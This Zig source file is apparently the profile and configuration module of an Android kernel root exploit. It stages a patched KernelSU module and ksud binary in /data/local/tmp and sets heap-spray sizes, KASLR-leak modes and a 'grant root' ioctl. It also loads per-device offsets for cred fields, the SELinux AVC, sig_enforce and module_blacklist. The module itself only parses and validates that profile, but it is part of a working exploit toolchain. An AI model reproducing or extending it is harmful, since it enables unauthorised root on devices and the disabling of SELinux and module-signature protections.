const std = @import("std");
const sys = @import("sys.zig");

pub const TR_PATH = "/sys/kernel/tracing";
pub const WORKDIR = "/data/local/tmp";
pub const PATCHED_KO = "/data/local/tmp/x70-patched.ko";
pub const STAGED_KSUD = "/data/local/tmp/x70-ksud";
pub const CFG_PATH = "/data/local/tmp/x70.cfg";
pub const GO_FLAG = "/data/local/tmp/go.flag";
pub const OUT_FINAL = "/data/local/tmp/x70.out";
pub const OUT_EXEC = "/data/local/tmp/x70.exec.out";
pub const OUT_SH = "/data/local/tmp/x70.sh.out";
pub const OUT_KSU = "/data/local/tmp/x70.ksu.out";

pub const DEFAULT_KO = "ksu.ko";
pub const DEFAULT_KSUD = "ksud";

pub const SPRAY_LEN = 1664;
pub const SPRAY_PAIRS = 24;
pub const TRACE_BUF_BYTES = 16 << 20;
pub const AVC_THRESHOLD_HIGH: u32 = 1048576;
pub const AVC_MAX_CAND = 16;
pub const CHILD_HELLO: u32 = 0x9941cce1;

pub const KSU_MAGIC1: u64 = 0xdeadbeef;
pub const KSU_MAGIC2: u64 = 0xcafebabe;
pub const KSU_IOCTL_GRANT_ROOT: c_ulong = 0x4b01;

pub const LeakMode = enum {
    auto,
    uhid,
    trace,
};

pub const UhidLeak = struct {
    worker_link: u64 = 0,
    worker_link_alt: [4]u64 = .{ 0, 0, 0, 0 },
    n_worker_link_alt: usize = 0,
    kaslr_idx: u32 = 0,
};

pub const TraceLeak = struct {
    link: u64 = 0,
    req: u64 = 0,
    site_low21: u64 = 0,
    attempts: usize = 0,
};

pub const Profile = struct {
    leak_mode: LeakMode = .auto,
    uhid: UhidLeak = .{},
    trace: TraceLeak = .{},
    dev_evbit: u32 = 0,
    dev_swbit: u32 = 0,
    dev_sw: u32 = 0,
    dev_num_vals: u32 = 0,
    dev_max_vals: u32 = 0,
    dev_vals: u32 = 0,
    cred_req: u64 = 0,
    blob_req_min: u64 = 0,
    blob_req_max: u64 = 0,
    avc_req: u64 = 0,
    trace_layout: u32 = 0,
    cred_site_low21: u64 = 0,
    blob_site_low21: u64 = 0,
    avc_site_low21: u64 = 0,
    selinux_avc: u64 = 0,
    sig_enforce: u64 = 0,
    module_blacklist: u64 = 0,
    cred_euid_off: u32 = 0,
    cred_cap1: u32 = 0,
    cred_cap2: u32 = 0,
    cred_cap3: u32 = 0,
    cred_fsuid_off: u32 = 0,
    min_pairs: usize = 0,
    have_slide: bool = false,
    slide: u64 = 0,
};

fn parseNum(comptime T: type, s: []const u8) !T {
    return std.fmt.parseInt(T, s, 0) catch error.BadProfile;
}

pub fn parseLeakMode(s: []const u8) !LeakMode {
    if (std.mem.eql(u8, s, "auto")) return .auto;
    if (std.mem.eql(u8, s, "uhid")) return .uhid;
    if (std.mem.eql(u8, s, "trace")) return .trace;
    return error.BadProfile;
}

fn validateProfile(p: *const Profile) !void {
    if (p.dev_evbit == 0 or p.dev_swbit == 0 or p.dev_sw == 0 or
        p.dev_num_vals == 0 or p.dev_max_vals == 0 or p.dev_vals == 0 or
        p.cred_req == 0 or p.blob_req_min == 0 or p.blob_req_max < p.blob_req_min or p.avc_req == 0 or
        p.cred_euid_off == 0 or p.cred_cap1 == 0 or p.cred_cap2 == 0 or p.cred_cap3 == 0 or p.cred_fsuid_off == 0 or
        p.min_pairs == 0)
    {
        return error.IncompleteProfile;
    }
}

pub fn loadProfile(path: [*:0]const u8, p: *Profile) !void {
    const data = sys.readFileAlloc(path) orelse return error.ReadFailed;
    defer sys.allocator.free(data);

    var lines = std.mem.splitScalar(u8, data, '\n');
    while (lines.next()) |raw_line| {
        const line = std.mem.trim(u8, raw_line, " \t\r\n");
        if (line.len == 0 or line[0] == '#') continue;
        const eq = std.mem.indexOfScalar(u8, line, '=') orelse continue;
        const key = std.mem.trim(u8, line[0..eq], " \t");
        const val = std.mem.trim(u8, line[eq + 1 ..], " \t");

        if (std.mem.eql(u8, key, "leak_mode")) p.leak_mode = try parseLeakMode(val) else if (std.mem.eql(u8, key, "worker_link")) p.uhid.worker_link = try parseNum(u64, val) else if (std.mem.eql(u8, key, "worker_link_alt")) {
            p.uhid.n_worker_link_alt = 0;
            var parts = std.mem.splitScalar(u8, val, ',');
            while (parts.next()) |part0| {
                const part = std.mem.trim(u8, part0, " \t");
                if (part.len == 0) continue;
                if (p.uhid.n_worker_link_alt >= p.uhid.worker_link_alt.len) break;
                p.uhid.worker_link_alt[p.uhid.n_worker_link_alt] = try parseNum(u64, part);
                p.uhid.n_worker_link_alt += 1;
            }
        } else if (std.mem.eql(u8, key, "kaslr_idx")) p.uhid.kaslr_idx = try parseNum(u32, val) else if (std.mem.eql(u8, key, "dev_evbit")) p.dev_evbit = try parseNum(u32, val) else if (std.mem.eql(u8, key, "dev_swbit")) p.dev_swbit = try parseNum(u32, val) else if (std.mem.eql(u8, key, "dev_sw")) p.dev_sw = try parseNum(u32, val) else if (std.mem.eql(u8, key, "dev_num_vals")) p.dev_num_vals = try parseNum(u32, val) else if (std.mem.eql(u8, key, "dev_max_vals")) p.dev_max_vals = try parseNum(u32, val) else if (std.mem.eql(u8, key, "dev_vals")) p.dev_vals = try parseNum(u32, val) else if (std.mem.eql(u8, key, "cred_req")) p.cred_req = try parseNum(u64, val) else if (std.mem.eql(u8, key, "blob_req_min")) p.blob_req_min = try parseNum(u64, val) else if (std.mem.eql(u8, key, "blob_req_max")) p.blob_req_max = try parseNum(u64, val) else if (std.mem.eql(u8, key, "avc_req")) p.avc_req = try parseNum(u64, val) else if (std.mem.eql(u8, key, "trace_layout")) p.trace_layout = try parseNum(u32, val) else if (std.mem.eql(u8, key, "cred_site_low21")) p.cred_site_low21 = (try parseNum(u64, val)) & 0x1fffff else if (std.mem.eql(u8, key, "blob_site_low21")) p.blob_site_low21 = (try parseNum(u64, val)) & 0x1fffff else if (std.mem.eql(u8, key, "avc_site_low21")) p.avc_site_low21 = (try parseNum(u64, val)) & 0x1fffff else if (std.mem.eql(u8, key, "selinux_avc")) p.selinux_avc = try parseNum(u64, val) else if (std.mem.eql(u8, key, "sig_enforce")) p.sig_enforce = try parseNum(u64, val) else if (std.mem.eql(u8, key, "module_blacklist")) p.module_blacklist = try parseNum(u64, val) else if (std.mem.eql(u8, key, "cred_euid_off")) p.cred_euid_off = try parseNum(u32, val) else if (std.mem.eql(u8, key, "cred_cap1")) p.cred_cap1 = try parseNum(u32, val) else if (std.mem.eql(u8, key, "cred_cap2")) p.cred_cap2 = try parseNum(u32, val) else if (std.mem.eql(u8, key, "cred_cap3")) p.cred_cap3 = try parseNum(u32, val) else if (std.mem.eql(u8, key, "cred_fsuid_off")) p.cred_fsuid_off = try parseNum(u32, val) else if (std.mem.eql(u8, key, "min_pairs")) p.min_pairs = try parseNum(usize, val) else if (std.mem.eql(u8, key, "trace_leak_link")) p.trace.link = try parseNum(u64, val) else if (std.mem.eql(u8, key, "trace_leak_req")) p.trace.req = try parseNum(u64, val) else if (std.mem.eql(u8, key, "trace_leak_site_low21")) p.trace.site_low21 = (try parseNum(u64, val)) & 0x1fffff else if (std.mem.eql(u8, key, "trace_leak_attempts")) p.trace.attempts = try parseNum(usize, val) else if (std.mem.eql(u8, key, "slide")) {
            p.slide = try parseNum(u64, val);
            p.have_slide = true;
        } else {
            sys.log("[-] unknown profile key: {s}\n", .{key});
            return error.BadProfile;
        }
    }
    try validateProfile(p);
}
